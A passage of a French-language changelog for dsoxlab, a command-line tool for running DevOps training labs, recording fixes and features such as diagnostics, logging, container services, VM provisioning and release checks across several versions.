  complète les champs et souligne les fautes à la frappe. Un dépôt de catalogue
  peut aussi valider son propre YAML en CI sans installer l'outil Python.

  Un schéma qui ment est pire qu'un schéma absent : il fait autorité à tort. Un
  test confronte donc les deux schémas au parseur **dans les deux sens** : il lit
  `models/lab.py` et `models/repo.py`, en extrait les clés qu'ils vont réellement
  chercher, et exige l'égalité avec les `properties` du schéma. Un champ lu par
  le code et absent du schéma échoue ; un champ inventé dans le schéma et lu
  nulle part échoue aussi ; et un nouveau mapping imbriqué dans le parseur échoue
  tant qu'il n'est pas décrit. Les valeurs énumérées sont confrontées aux
  constantes du code plutôt que recopiées.

- **La v1 du contrat est écrite** : [`docs/contract-v1.fr.md`](docs/contract-v1.fr.md)
  et sa version anglaise listent chaque champ, s'il est obligatoire, les valeurs
  énumérées, ce qui peut être ajouté sans changer de version, ce qui exigerait une
  v2, et le chemin de migration vers cette v2 avec la commande qui aidera.

### Modifié

- `discovery/scanner.py` gagne `scan_catalog()`, qui rend les labs **et** les
  fichiers qu'il a dû écarter. `discover_labs()` garde sa signature et son
  comportement, en enveloppe. Les appelants qui veulent dire à l'utilisateur ce
  qui manque le peuvent désormais ; les autres ne changent pas.

## [0.1.45] - 2026-08-19

### Ajouté

- **`dsoxlab demo` : un premier lab jouable juste après l'installation, sans
  rien cloner ni provisionner.** Entre `uv tool install dsoxlab` et le premier
  lab joué, il y avait une connaissance implicite : savoir que les labs vivent
  dans d'autres dépôts, savoir lesquels, savoir qu'il faut se placer dedans. Qui
  installait l'outil et le lançait là où il se trouvait n'obtenait rien, avec un
  code de retour `0` pour dire que tout allait bien.

  Le catalogue de démonstration porte un seul lab `shell`, et **son sujet est
  dsoxlab lui-même** : la boucle run / course / challenge / hint / check, rien
  d'autre. C'est ce qui l'écarte de l'anti-pattern que le projet s'interdit,
  embarquer des templates de labs pour un domaine technique. Le parcourir prend
  cinq minutes et finit sur 100/100, un chemin qu'un test de bout en bout joue
  en entier.

  Une installation existante n'est jamais écrasée : ce répertoire porte la
  progression et les réponses de l'apprenant, et `--force` est exigé pour
  repartir de zéro.

- **La documentation ne peut plus mentir sur la CLI.** Un test ferme les deux
  sens : toute commande citée dans la documentation existe, et toute commande de
  la CLI est décrite dans `fullhelp`, en anglais comme en français. Il a
  immédiatement trouvé que `provision`, `destroy`, `ssh` et `status` n'étaient
  décrites **nulle part** dans le guide, alors que ce sont les quatre commandes
  d'infrastructure. Elles le sont désormais.

- **Le README ouvre sur l'installation de l'utilisateur, pas du contributeur.**
  Il commençait par `git clone` puis `uv tool install --editable .`, une
  procédure de développement, alors que le paquet est publié sur PyPI et que
  `doctor` recommandait déjà l'installation par PyPI. Qui suivait le README se
  retrouvait avec une copie éditable dont il n'avait aucune raison de vouloir.
  Le parcours devient : installer, jouer un lab, puis choisir un catalogue.

- **La table des commandes est générée depuis la CLI**
  (`scripts/generer-doc.py`), entre marqueurs, dans les deux langues. Écrite à
  la main, elle avait dérivé sans bruit : elle décrivait encore `dsoxlab clean`
  exécutant un `cleanup.sh`, que le zéro-bash interdit, et il y manquait `demo`
  et `support`. Un hook pre-commit et un test refusent une version périmée.

### Corrigé

- **La section Persistance était fausse sur ses trois points.** Elle annonçait
  `~/.local/share/dsoxlab/progress.db`, un `~/.config/dsoxlab/config.yaml` et
  une surcharge par `XDG_CONFIG_HOME`. Vérifié dans le code : la base est
  `<catalogue>/.dsoxlab.db`, aucun fichier de configuration n'est lu nulle part,
  et les variables réellement honorées sont `XDG_DATA_HOME`, `XDG_STATE_HOME` et
  `XDG_CACHE_HOME`. La progression est **par catalogue**, ce que la section dit
  désormais.

- **Cinq commandes manquaient au `fullhelp`**, dont quatre de longue date :
  `provision`, `status`, `ssh`, `destroy`, et la nouvelle `demo`. Une commande
  absente du guide n'existe pas pour qui le lit.

## [0.1.44] - 2026-08-19

### Ajouté

- **`dsoxlab support` : un rapport de diagnostic prêt à coller dans une issue.**
  Répondre à « ça ne marche pas » supposait de redemander la version, le
  système, le provider, le catalogue, l'état de chaque dépendance. Chaque
  aller-retour coûte une journée, et l'outil connaissait déjà toutes les
  réponses. La commande les rassemble d'un bloc en Markdown, avec `--json` pour
  le même contenu en document machine.

  **Anonymisé par défaut, et testé comme tel**, parce que ce rapport est fait
  pour être collé publiquement : le répertoire personnel devient `~`, le nom
  d'utilisateur devient `<user>`, les adresses IPv4 publiques deviennent `<ip>`,
  et le nom de machine n'est tout simplement jamais collecté. Les adresses
  privées restent lisibles délibérément : `10.10.30.11` est une VM de lab, elle
  ne désigne personne hors du réseau local, et la masquer rendrait inexploitable
  tout rapport portant sur l'infrastructure.

  Le gabarit d'issue et les deux `CONTRIBUTING` demandent désormais ce rapport
  plutôt que trois champs à recopier à la main.

- **`--verbose` / `-v`, `--debug`, et un journal persistant.** Onze modules du
  moteur écrivent dans un logger, et aucun de ces messages n'atteignait jamais
  un utilisateur ni un fichier. Le cas le plus coûteux est connu : un `lab.yaml`
  qui lève au parsing est avalé par un `logger.warning` puis un `continue`, donc
  le lab disparaît du catalogue **sans un mot**. C'est le premier symptôme que
  rencontre un auteur de catalogue, et le plus difficile à diagnostiquer.

  Les avertissements sont désormais affichés par défaut, parce qu'un lab disparu
  est une perte réelle de contenu, que l'auteur comme l'apprenant ont besoin de
  voir. `-v` ajoute le niveau informatif, `-vv` (ou `--debug`) le détail complet,
  et `DSOXLAB_LOG` fait de même là où la ligne de commande échappe.

  Le diagnostic part toujours sur la **sortie d'erreur**, jamais sur la sortie
  standard : `--json` reste lisible par un programme même en mode verbeux, ce
  qu'un test épingle.

  Un journal tournant est écrit dans `~/.local/state/dsoxlab/dsoxlab.log` quelle
  que soit l'option, borné à 1 Mo et trois archives. C'est lui qui permet de
  joindre une trace à un rapport de bug *après coup*, au lieu de demander à
  l'utilisateur de reproduire avec la bonne option. Un journal impossible à
  écrire (HOME en lecture seule, disque plein) ne fait jamais échouer la
  commande : c'est un confort, pas une dépendance.

## [0.1.43] - 2026-08-19

Trois défauts qui ne se manifestaient que chez l'utilisateur : une complétion
qui ne complétait pas, un lanceur qui ne lançait pas, et une CLI qui refusait
de démarrer à cause de son propre fichier d'état.

### Corrigé

- **La complétion interrogeait la CLI par une variable qu'elle n'écoute pas.**
  Le script généré employait `_DSOXL_COMPLETE`, quand Click dérive
  `_DSOXLAB_COMPLETE` du nom du programme. dsoxlab répondait donc par sa page
  d'aide, que le shell tentait d'évaluer à chaque tabulation. Le fichier zsh
  était mal nommé par-dessus (`_dsoxl` au lieu de `_dsoxlab`), donc zsh ne le
  chargeait jamais, quel qu'en soit le contenu. La variable est désormais
  dérivée du nom du programme au lieu d'être recopiée : les deux ne peuvent
  plus diverger.

- **Le wrapper généré cassait sur tout chemin contenant une espace.** Il
  écrivait `exec /home/moi/My Tools/dsoxlab "$@"` sans quoting, ce que le shell
  découpait en deux arguments avant de répondre « not found ». Le chemin passe
  maintenant par `shlex.quote`.

- **`dsoxlab install` n'écrase plus le lanceur de `uv tool` ni de `pipx`.** Il
  écrit exactement là où ces outils posent le leur. Le dégât était pire qu'un
  simple écrasement, et il a fallu un test de mutation pour le voir : écrire
  dans un lien symbolique écrit dans **sa cible**, donc dsoxlab remplaçait le
  binaire réel de uv par un script qui s'exécutait lui-même. Le lien survivait,
  `resolve()` ne bougeait pas, et la commande bouclait à l'infini. Quand un
  lanceur mène déjà à ce binaire, on n'y touche plus.

- **Un `.dsoxlab-context.json` malformé n'emporte plus toute la CLI.** Le
  `except` ne couvrait que `JSONDecodeError` et `OSError`, alors que `null`
  levait `TypeError`, `"foo"` levait `ValueError`, une racine non-objet levait
  `AttributeError`, et un fichier d'octets arbitraires levait
  `UnicodeDecodeError`, qui descend de `ValueError` et non d'`OSError`. Treize
  formes malformées sont désormais absorbées en un contexte vide, avec un
  avertissement qui nomme le fichier. Perdre le contexte coûte un
  `dsoxlab use` ; lever coûtait toutes les commandes, y compris celles qui
  n'ont rien à voir avec lui.

## [0.1.42] - 2026-08-19

Un audit joué sur une VM Ubuntu 24.04 neuve a mesuré **six interventions non
documentées** entre un `dsoxlab doctor` vert et le premier lab vm jouable. Un
débutant s'arrête à la première. Cette version comble l'écart : le diagnostic
nomme désormais ce qui manque, avant l'échec plutôt qu'après.

### Corrigé

- **`ansible-core` est déclaré en dépendance, et un lab vm peut enfin
  tourner.** `ansible-runner` ne le tire pas, contrairement à ce qu'affirmait
  le commentaire de ce projet : le tool installé pesait 18 Mo et son `bin/` ne
  contenait ni `ansible` ni `ansible-playbook`. Tout `dsoxlab run` sur un lab
  vm sortait en `rc=127`, code shell de « commande introuvable », que rien ne
  traduisait. Le contrôle aggravait le cas en ne testant que l'import du module
  `ansible_runner` : il répondait OK sur une machine où aucun playbook ne
  pouvait tourner. Il teste maintenant les deux moitiés, et le message nomme
  `ansible-core` au lieu d'envoyer réinstaller ce qui est déjà là.

- **`instructor bootstrap` ne sort plus en 0 après avoir affiché une erreur
  bloquante.** Il annonçait « ✘ terraform absent du PATH » et rendait un
  succès. Un apprenant qui vérifie son code de retour, ou un script
  d'installation, en concluait que tout allait bien, alors que la clé SSH
  venait d'être créée pour une infrastructure que rien ne pourrait
  provisionner.

- **Le message d'erreur de Terraform ne renvoie plus vers une commande qui ne
  l'installe pas.** `provision` disait « Lance : dsoxlab instructor bootstrap »,
  qui se contente à son tour de signaler l'absence. La boucle était fermée. Il
  donne désormais l'URL d'installation.

- **`doctor` n'écrit plus « non requis ici » au-dessus d'un composant qui est
  requis.** Sur un catalogue de 64 labs vm sur 84 dont aucun provider n'est
  encore choisi, les deux hyperviseurs figuraient sous « Informatif, non requis
  ici », suivis de « ces composants ne bloquent rien dans ce dépôt ». Les
  contrôles restent délibérément hors du tableau requis, car `--fix`
  proposerait sinon d'installer kvm **et** incus pour un choix qui n'est pas
  fait : c'est le libellé qui devait dire la vérité.

### Ajouté

- **`doctor` vérifie Terraform, `ansible-playbook`, le pool libvirt et l'outil
  ISO.** Terraform n'était vérifié nulle part, alors que `provision` ne peut
  rien faire sans lui. Le pool libvirt `default` n'existe pas sur une
  installation fraîche, et le provisionnement échouait sur un « Pool Not Found »
  brut. Incus fabrique son CD-ROM `agent:config` sur l'hôte, donc sans
  `genisoimage` aucune instance ne démarre. Chacun n'apparaît que là où il
  s'applique : un catalogue entièrement shell n'en voit aucun, et les contrôles
  de configuration se taisent tant que l'hyperviseur lui-même manque, pour
  qu'une seule cause ne produise pas trois lignes rouges.

- **Le pool de stockage libvirt est configurable** par
  `meta.yml: infra.providers.kvm.storage_pool`. Le nom était écrit en dur à
  quatre endroits du template KVM, donc un dépôt ne pouvait pas viser le sien.

- **Les échecs connus du provisionnement viennent avec leur cause et leur
  correctif.** Terraform est exact mais opaque pour qui découvre l'outil. Trois
  messages ont une cause connue et un remède d'une ligne : AppArmor qui refuse
  les disques des VM, le pool de stockage absent, et une machine laissée par un
  provisionnement précédent en échec. Le cas AppArmor n'est avancé qu'**après**
  l'échec et jamais en prédiction : mesuré sur une machine où AppArmor est
  actif, l'override absent, et huit domaines libvirt en fonctionnement sans
  incident, son absence ne prouve donc rien à elle seule.

## [0.1.41] - 2026-08-19

### Ajouté

- **`DSOXLAB_HOST_READY_TIMEOUT` règle la durée pendant laquelle `provision`
  attend qu'un hôte devienne joignable.** Le délai était figé à 180 s. Sur une
  machine modeste, le démarrage simultané de plusieurs VM sature le processeur :
  un rapport d'usage a mesuré un hôte prêt à 181 s, une seconde après l'abandon
  de l'attente, quand un audit sur 8 vCPU mesurait les mêmes hôtes prêts en
  45 s. Le facteur limitant est le processeur au démarrage parallèle, et le
  matériel de l'apprenant est une propriété de sa machine plutôt que du dépôt de
  labs : c'est donc une variable d'environnement et non une clé du `meta.yml`.
  Une valeur qui n'est pas un nombre positif retombe sur le défaut au lieu de
  faire échouer le provisionnement, et le message d'expiration nomme désormais
  la variable.

- **Les VM AlmaLinux installent l'agent Incus depuis le CD-ROM `agent:config`
  quand l'image ne l'a pas fait elle-même.** La famille RHEL ne fournit pas le
  driver 9p (mesuré : aucune entrée `9p` dans `/proc/filesystems`), qui est la
  voie par laquelle les images cloud récupèrent normalement cet agent. Sans
  agent, Incus ne remonte aucune IP et l'attente expire sur une VM qui a
  pourtant parfaitement démarré.

  Il s'agit d'un filet de sécurité et non de la correction d'un défaut
  reproduit : sur Incus 6.0.0 avec `images:almalinux/10/cloud`, l'agent arrive
  déjà par ce même CD-ROM et le provisionnement réussit sans ce bloc. Il couvre
  les environnements où ce n'est pas le cas, ce qu'un utilisateur a rapporté en
  usage réel.

  Le bloc est sans effet partout ailleurs, et il se décide sur la présence de
  `install.sh` plutôt que sur celle de `/dev/sr0`, car le provider KVM attache
  lui aussi un CD-ROM (son seed NoCloud). Il ne peut pas non plus sortir en
  erreur : un `runcmd` en échec fait finir cloud-init en `status: error`, ce qui
  suffit à bloquer cette même attente.

## [0.1.40] - 2026-08-13

### Corrigé

- **Un conteneur debout n'est réutilisé que s'il correspond à la déclaration.**
  La réutilisation se décidait sur le seul nom du conteneur. Deux labs d'un même
  dépôt déclarant un service sous le même `name` mais avec des `ports`, `env`,
  `image` ou `run_args` différents se partageaient donc le conteneur du premier
  arrivé : le second démarrait sur un service qui n'avait ni ses ports ni ses
  arguments de lancement, échouait là où l'apprenant n'avait rien fait de faux,
  et rien n'en disait la raison. La configuration déclarée est désormais
  estampillée sur le conteneur en label au `docker run`, puis comparée à la
  réutilisation ; un conteneur divergent est remplacé. Un conteneur laissé par
  une version antérieure ne porte pas de label : il est traité comme divergent
  et recréé une fois.

## [0.1.39] - 2026-07-28

### Ajouté

- **Les services d'un dépôt partagent un réseau Docker et se joignent par leur
  nom.** Un lab a souvent besoin de plusieurs conteneurs — une application et sa
  base. Sur le bridge par défaut de Docker, aucune résolution par nom n'existe :
  l'application ne peut joindre sa base que par une IP que personne ne connaît
  d'avance, si bien qu'un tel lab ne pouvait tout simplement pas se déclarer.
  Chaque service rejoint désormais un réseau *user-defined* `dsoxlab-<repo_id>`
  avec son `name` déclaré pour alias, ce qui rend `DATASOURCES_DEFAULT_HOST: db`
  écrivable dans un `lab.yaml`. Le réseau est créé à la demande et survit à une
  création concurrente.

## [0.1.38] - 2026-07-28

### Ajouté

- **`runtime.services[].post_start` : un service peut être initialisé, pas
  seulement démarré.** Un conteneur qui boote est rarement un service
  utilisable : une base veut son schéma, un coffre ses secrets, un registre son
  dépôt. Jusqu'ici cette étape retombait sur un script bash à la racine du lab,
  que l'apprenant devait penser à lancer — d'où des labs qui se skippent quand
  le service manque, ou qui échouent quand il est là mais vide. Les commandes
  déclarées sont jouées dans le conteneur une fois le service prêt, par
  `docker exec` et **sans shell** (ni expansion, ni pipe, ni redirection).
  Chaque entrée s'écrit au choix en chaîne lisible
  (`vault kv put secret/lab k=v`, découpée à la manière du shell, guillemets
  respectés) ou en argv explicite (`["vault", "kv", "put", …]`).

  Elles sont **rejouées à chaque démarrage**, y compris sur un conteneur déjà
  debout : c'est ce qui rend l'état de départ identique d'un lab à l'autre,
  quoi qu'ait laissé l'exercice précédent — elles doivent donc être
  idempotentes, au même titre qu'un `setup.yaml`. Une commande en échec lève
  `ServiceError` et arrête le lab en nommant la commande fautive et la sortie du
  service, plutôt que de laisser les tests enregistrer un 0 silencieux.

  dsoxlab reste agnostique du domaine : il exécute ce que le lab déclare, et ne
  sait ni ce qu'est un secret ni ce qu'est un schéma.

- **`runtime.services[].ready_exec` : le seul signal fiable de disponibilité.**
  `ready_tcp` seul est un **faux positif dès que le port est publié** : Docker
  installe son proxy sur le port de l'hôte **au moment du `run`**, et ce proxy
  accepte les connexions avant que le service écoute. Mesuré, pas supposé — une
  connexion réussit sur un `-p 8299:1234` dont le conteneur n'écoute nulle part.
  La sonde déclarée ici s'exécute **dans** le conteneur (`vault status`,
  `pg_isready`, `redis-cli ping`…) et est réessayée jusqu'à son succès ou
  l'expiration de `ready_timeout`. Elle doit être sans effet : l'initialisation,
  c'est `post_start`, qui attend désormais que la sonde soit satisfaite.

### Corrigé

- **`ready_tcp` documenté pour ce qu'il est : un port de l'HÔTE.** La docstring
  disait « dans le conteneur, côté hôte », ce qui se lit dans les deux sens. La
  nuance devient un piège dès qu'un lab remappe pour cohabiter : avec
  `ports: ["8201:8200"]`, un `ready_tcp: 8200` sonde le 8200 de l'hôte, donc le
  service de quelqu'un d'autre, et le déclare prêt.

## [0.1.37] - 2026-07-28

### Corrigé

- **Un lab `shell` peut enfin livrer un module local.** `ShellRuntime` copiait
  chaque fixture sur son **nom de base** : `modules/stockage/main.tf` atterrissait
  donc en `main.tf` et **écrasait silencieusement** le `main.tf` de la racine.
  Tout lab qui enseigne les modules Terraform était de ce fait impossible à
  construire, et la panne était invisible : le workdir avait l'air correct, seul
  son contenu était faux. Le docstring du module promettait déjà
  `<lab>/fixtures/<fichier>` → `<lab>/<workdir>/<fichier>`, exemples en
  sous-répertoire compris : le code contredisait son propre contrat. Le chemin
  déclaré est désormais **préservé**, et les répertoires intermédiaires sont
  créés. Un chemin absolu ou contenant `..` est refusé avec un avertissement au
  lieu d'être suivi, de sorte qu'une fixture n'écrit jamais hors du workdir.
  Strictement additif : aucune des **136** fixtures déclarées dans les trois
  dépôts de labs ne comporte de `/`, donc aucun lab existant ne change de
  comportement.

## [0.1.36] - 2026-07-27

### Ajouté

- **Les services conteneurisés dont un lab a besoin, démarrés automatiquement.**
  Certains labs `shell` ciblent une API que le poste n'héberge pas (un émulateur
  de cloud, une base de données, un registre). Plutôt qu'un `docker run` manuel
  dans chaque scénario, un lab déclare désormais son service dans
  `runtime.services`, et dsoxlab démarre le conteneur avant `run`/`check` et
  l'arrête à `clean`. Le moteur reste **agnostique du domaine** : il lance
  **l'image que le lab déclare**, sur les ports que le lab déclare, et ne connaît
  rien du produit émulé. Chaque conteneur est nommé `dsoxlab-<repo_id>-<service>`,
  et `ready_tcp` attend que le port accepte une connexion avant de continuer. Le
  moteur est Docker ; s'il est injoignable, `run`/`check` échouent avec un
  message clair plutôt qu'une traceback Docker. Vérifié en live contre
  l'émulateur cloud du dépôt : le service monte sur son port et est retiré au
  `clean`.

Les deux corrections viennent d'une campagne de validation complète sur un
catalogue de 84 labs : un incident, et une fuite que la campagne a rendue
visible.

### Corrigé

- **`instructor bootstrap` pouvait écrire une clé SSH hors de tout dépôt de
  labs.** Elle créait `<root>/ssh/id_ed25519` d'après ce que rendait
  `get_lab_home()`, or cette fonction retombe sur le **répertoire courant**
  quand elle ne trouve aucun `meta.yml`. Lancée depuis le dépôt de l'outil, la
  commande y a donc déposé une clé privée sans passphrase, dans un dépôt public
  qu'aucun `.gitignore` ne couvrait. Le hook `detect-private-key` aurait refusé
  le commit (vérifié : il sort en 1 avec « Private key found »), donc rien n'a
  fui, mais un hook se contourne avec `--no-verify` et une clé de lab n'a rien
  à faire là. La commande refuse désormais quand la cible n'a pas de `meta.yml`,
  et nomme la solution (`--lab-home`). Défense en profondeur : `ssh/`, `*.pem`,
  `id_ed25519` et `id_rsa` sont maintenant gitignorés ici.
- **Un descripteur de fichier fuyait à chaque playbook joué.** `_read_stdout()`
  lisait le fichier d'artefact d'`ansible-runner` sans jamais le refermer.
  Anodin sur un lab, mesurable sur une campagne qui en enchaîne 84. Le
  `ResourceWarning` qui le signalait se noyait dans le bruit des
  `DeprecationWarning` de la bibliothèque elle-même : une fois ce bruit filtré,
  un lab `vm` est passé de 26 warnings à zéro.

## [0.1.34] - 2026-07-27

### Corrigé

- **21 textes affichés ignoraient `DSOXLAB_LANG`.** La règle i18n (« tout
  texte affiché passe par `_()` ») n'existait qu'en prose, et la prose ne
  tient pas : des libellés étaient revenus en dur. Les uns en français, donc
  affichés en français sous `DSOXLAB_LANG=en` (aides de
  `dsoxlab use --provider`, `provision --host`, `destroy --host`,
  `Host inconnu`, `Cible Terraform`, tout le pré-vol sudo de `doctor --fix`) ;
  les autres en anglais, donc affichés en anglais sous `DSOXLAB_LANG=fr`
  (tous les libellés de barres de progression : tâches Ansible,
  `Terraform init complete`, `Nothing to do`, progression des tests). Ils
  vivent désormais dans les catalogues EN et FR, qui atteignent 315 clés
  appariées.
- **`destroy --host` avait perdu son avertissement le plus utile** pendant
  l'extraction, il est rétabli : Terraform détruit aussi tout ce qui dépend de
  la cible, donc l'option n'isole **pas** une VM des autres.

### Ajouté

- **Un garde-fou qui maintient la règle vraie**
  (`tests/test_i18n_coverage.py`) : il analyse `cli.py` et rejette tout
  `help=`/`description=` qui n'est pas un appel `_()`, ainsi que toute phrase
  en dur passée à `error/info/warn/success`. La mise en forme pure autour de
  valeurs déjà traduites (`f"  ✔ {fqdn} ({ip})"`) reste acceptée. Le garde-fou
  a été passé sur le commit précédent, où il signale les 21 violations : on
  sait donc qu'il échoue quand il le doit.

## [0.1.33] - 2026-07-27

Les deux changements viennent du retour d'un apprenant sur sa première
session : la première commande lancée affichait trois erreurs, et le premier
cours lu défilait hors de l'écran.

### Corrigé

- **`doctor` annonçait `pytest` introuvable alors que `check` le lançait très
  bien.** Le diagnostic cherchait un binaire `pytest` dans le `PATH`, quand
  `check` passe par `resolve_pytest_cmd()`, qui commence par
  `sys.executable -m pytest`, c'est-à-dire l'environnement de l'outil, où
  pytest et pytest-testinfra sont des dépendances déclarées. Le tableau
  affichait donc du rouge sur un composant qui fonctionnait, et la
  remédiation proposée (`uv add --dev pytest pytest-testinfra`) faisait
  installer à l'apprenant ce qu'il possédait déjà. Les deux chemins partagent
  désormais la même résolution, et un pytest introuvable renvoie à la
  réinstallation de l'outil.

### Modifié

- **`doctor` sépare ce qui bloque ce dépôt de ce qui l'informe.** Un dépôt
  dont tous les labs sont `shell` n'a besoin d'aucun hyperviseur ; un dépôt
  qui a choisi `kvm` n'a pas besoin d'incus. Ces contrôles passent dans un
  tableau *Informatif* qui n'affiche jamais de rouge et que `--fix` ne touche
  pas, avec une ligne qui dit pourquoi ils ne sont pas requis ici. Sur un
  catalogue comme `terraform-training` (aucun bloc `infra:`, tous les labs
  `shell`), le diagnostic est désormais entièrement vert.
- **Un provider non résolu est présenté comme une décision, pas comme une
  panne.** Quand le `meta.yml` déclare plusieurs candidats et qu'aucun n'est
  actif, le contrôle reste bloquant — `provision` ne peut pas tourner — mais
  porte un statut *à choisir* et nomme la commande à taper. Il reste un
  conseil, jamais un correctif automatique : choisir le provider à la place
  de l'apprenant déciderait en silence de la façon dont ses labs tournent.
- **`--fix` annonce ses limites.** Il n'a jamais traité que les composants
  pour lesquels il détient une commande ; la sortie le dit maintenant, et
  renvoie à la remédiation manuelle quand rien n'est automatisable.

### Ajouté

- **Les affichages longs passent par le pager.** `course` déverse un README
  entier quand le lab ne déclare pas de `course.yaml`, soit jusqu'à un
  millier de lignes dans les catalogues existants, que le scrollback d'un
  terminal local ne permet pas de remonter. `course` et `challenge` paginent
  désormais leur sortie dès qu'elle dépasse la hauteur de l'écran. Jamais
  dans un tube ni une redirection, pour qu'une sortie scriptée reste du texte
  brut, et jamais pour ce qui tient déjà à l'écran. `$DSOXLAB_PAGER` (puis
  `$PAGER`) choisit le pager, `less -R` par défaut ; `--no-pager` rétablit le
  déversement brut.

## [0.1.32] - 2026-07-23

### Ajouté

- **Support de Debian 12 (bookworm) sur les trois providers.** La distro
  `debian12` était déjà associée à une image (URL qcow2 pour kvm, alias
  `images:debian/12/cloud` pour incus) et à un template cloud-init `debian`,
  mais ce template n'existait pas : tout host déclarant `distro: debian12`
  échouait au provision. Ajout de `templates/cloud-init/debian.yaml.tmpl` (mêmes
  comptes de service `student`/`ansible` et même durcissement que les autres
  distros). Debian 12 se provisionne désormais sur kvm, incus et outscale.
- **Distros récentes câblées sur tous les providers** : `debian13` (trixie) et
  `ubuntu26` (26.04 LTS, Resolute Raccoon), en plus de `alma9` et `ubuntu22`.
  Chaque provider expose désormais le même jeu de sept distros (URL d'images
  kvm, alias `images:` incus, OMI pinées outscale), vérifié par
  `test_cloud_init_templates.py`. URL d'images confirmées disponibles avant
  câblage.
- **Test de non-régression sur la cohérence distro/cloud-init**
  (`tests/test_cloud_init_templates.py`) : toute distro mappée par un provider
  doit avoir son template cloud-init, les trois providers doivent exposer le
  même jeu de distros, et `debian12` doit être câblé partout. C'est le garde-fou
  qui a manqué au `debian.yaml.tmpl` absent.

### Corrigé

- **Outscale ne mappait des OMI que pour `alma10` et `ubuntu24`** alors que
  `distro_to_template` en promettait cinq. Un host déclarant `alma9`, `ubuntu22`
  ou `debian12` sur outscale se résolvait en OMI vide et un échec Terraform
  opaque. `image_ids` couvre désormais tout le jeu (chaque entrée gardant son
  défaut `""`, un catalogue ne pin que les OMI qu'il utilise), avec les clés
  correspondantes `image_id_alma9` / `image_id_ubuntu22` / `image_id_debian12`
  documentées dans `variables.tf`.
- **`element N has vanished` à l'ajout d'un host sur un réseau KVM existant.**
  Le provider `dmacvicar/libvirt` ne sait pas mettre à jour un réseau en place :
  modifier `ips[].dhcp.hosts` le pousse à recréer le réseau (issue #468), ce qui
  échoue et couperait la connectivité de toutes les VM attachées. Le réseau est
  désormais figé après création (`lifecycle { ignore_changes = [ips] }`) ; les
  baux DHCP des hosts ajoutés ensuite sont posés à chaud via `virsh net-update`,
  dans une nouvelle étape `_ensure_kvm_dhcp_leases` jouée avant l'apply des
  domaines.
- **Collision de MAC entre dépôts partageant un hôte (KVM).** Les MAC étaient
  `52:54:00:cd:00:<idx>`, identiques d'un dépôt à l'autre : deux catalogues qui
  tournent en parallèle donnaient la même MAC à leurs VM de même index, et l'une
  devenait injoignable (`No route to host` silencieux). Les deux octets du
  milieu sont maintenant dérivés d'un hash du `repo.id`, rendant les MAC uniques
  par dépôt : le pendant en couche 2 de l'isolation par CIDR déjà en place. Les
  VM KVM existantes doivent être re-provisionnées pour prendre les nouvelles MAC.

## [0.1.31] - 2026-07-23

### Corrigé

- **`dsoxlab next` proposait les labs dans l'ordre alphabétique.** Le tri
  pédagogique s'appuie sur `bloc_order`, que le scanner ne posait jamais : il
  restait à 0 sauf mention explicite dans un `lab.yaml`, et le tri retombait
  sur l'`id`. Un débutant se voyait proposer `ansible-vault` avant son premier
  playbook, ou l'écriture d'un script Bash avant d'avoir ouvert un terminal.
  Mesuré : **19 sections sur 22** dans le dépôt Ansible.
  Le `meta.yml` est documenté comme pilotant cet ordre ; il le pilote
  désormais vraiment. Le scanner dérive la position depuis
  `sections[].labs[]`, donc aucun dépôt n'a à recopier l'information dans ses
  `lab.yaml` : 197 fichiers n'ont plus besoin d'être touchés. Un `bloc_order`
  explicite reste prioritaire.

## [0.1.30] - 2026-07-23

### Ajouté

- **Trois contrôles de structure supplémentaires.** Le **barème** d'abord :
  dsoxlab note **par test**, donc un lab qui annonce cinq tâches à 20 points
  mais compte six tests attribue en réalité 16,7 points par tâche, et le
  barème affiché ment sans que personne puisse le deviner. Il ne se déclenche
  que si l'énoncé annonce des points par tâche : un examen blanc qui vérifie
  plusieurs points par tâche fait un autre choix, tout aussi valable. La
  **parité des langues** ensuite, un `.fr.md` sans équivalent laissant
  l'autre moitié des apprenants sur un contenu absent ou périmé. Les
  **cibles vm** enfin, dont le FQDN ne se vérifiait qu'au moment de jouer le
  lab, sur la machine de l'apprenant et après provisionnement, alors qu'il
  est lisible dans le contrat.
- **`validate-structure` contrôle désormais le contenu, pas seulement la
  présence des fichiers.** Trois dérives silencieuses, qu'aucun test
  fonctionnel n'attrape parce qu'elles ne cassent pas l'exécution d'un lab :
  un **lien relatif mort** dans un Markdown (le dépôt Ansible en comptait 150
  le jour où le contrôle y a été écrit), une **solution laissée en clair**
  (irrattrapable : git la garde pour toujours), et un **`doc_url` qui ne
  répond plus**, via l'option `--check-urls` puisqu'elle sort sur le réseau.
  Ces contrôles étaient recopiés à la main dans chaque dépôt de labs ; ils
  profitent maintenant à tous. Le contrôle des solutions ne s'applique qu'aux
  dépôts qui tiennent un répertoire `solution/` : son absence n'est pas une
  faute, c'est un autre choix.

## [0.1.29] - 2026-07-23

### Corrigé

- **`check-release.py` concluait « Tout est bon » alors qu'il venait de
  signaler une CI en cours.** Son premier usage réel l'a montré : le message
  final contredisait l'avertissement, et invitait à taguer précisément quand
  `RELEASING` demande d'attendre. Une CI en cours est désormais une
  **attente** et non une simple note : le script sort en 2 avec « il est trop
  tôt », distinct de l'échec (1) où quelque chose est à corriger, et du feu
  vert (0).

## [0.1.28] - 2026-07-23

### Ajouté

- **Un contrôle local à lancer avant de poser un tag** :
  `python3 scripts/check-release.py`. Le garde-fou ajouté en 0.1.27 vit dans
  le workflow, donc il ne parle qu'une fois le tag poussé : il faut alors le
  supprimer en local et sur le dépôt distant. Ce script rejoue les mêmes
  vérifications à froid, plus celles que `RELEASING` confiait à la vigilance
  humaine : arbre propre, `main` à jour, tag cohérent avec `pyproject.toml`,
  section de CHANGELOG présente **dans les deux langues**, `uv.lock` aligné,
  version encore libre sur PyPI, CI verte sur le commit. Il affiche tous les
  verdicts d'une traite, puis la commande exacte à lancer.

## [0.1.27] - 2026-07-23

### Corrigé

- **Le workflow de release publiait sous un tag qui ne correspondait pas à la
  version empaquetée.** Le build lit `pyproject.toml`, le tag ne sert qu'aux
  notes : rien ne vérifiait qu'ils concordent. Deux fois de suite, un tag posé
  sur un commit dont la version avait déjà bougé a produit une publication
  fausse. `v0.1.22` a republié 0.1.21, et `v0.1.25` a construit puis publié
  0.1.26 sous le mauvais tag, si bien que PyPI n'a jamais reçu de 0.1.25. Le
  workflow refuse désormais et dit quoi faire.

## [0.1.26] - 2026-07-23

> Publiée sous le tag `v0.1.25`, posé sur un commit qui portait déjà le bump
> 0.1.26 : PyPI n'a donc jamais reçu de 0.1.25, et tout ce que cette version
> annonçait est présent ici.

### Corrigé

- **L'icône de runtime décalait l'affichage.** Les emoji de largeur double, et
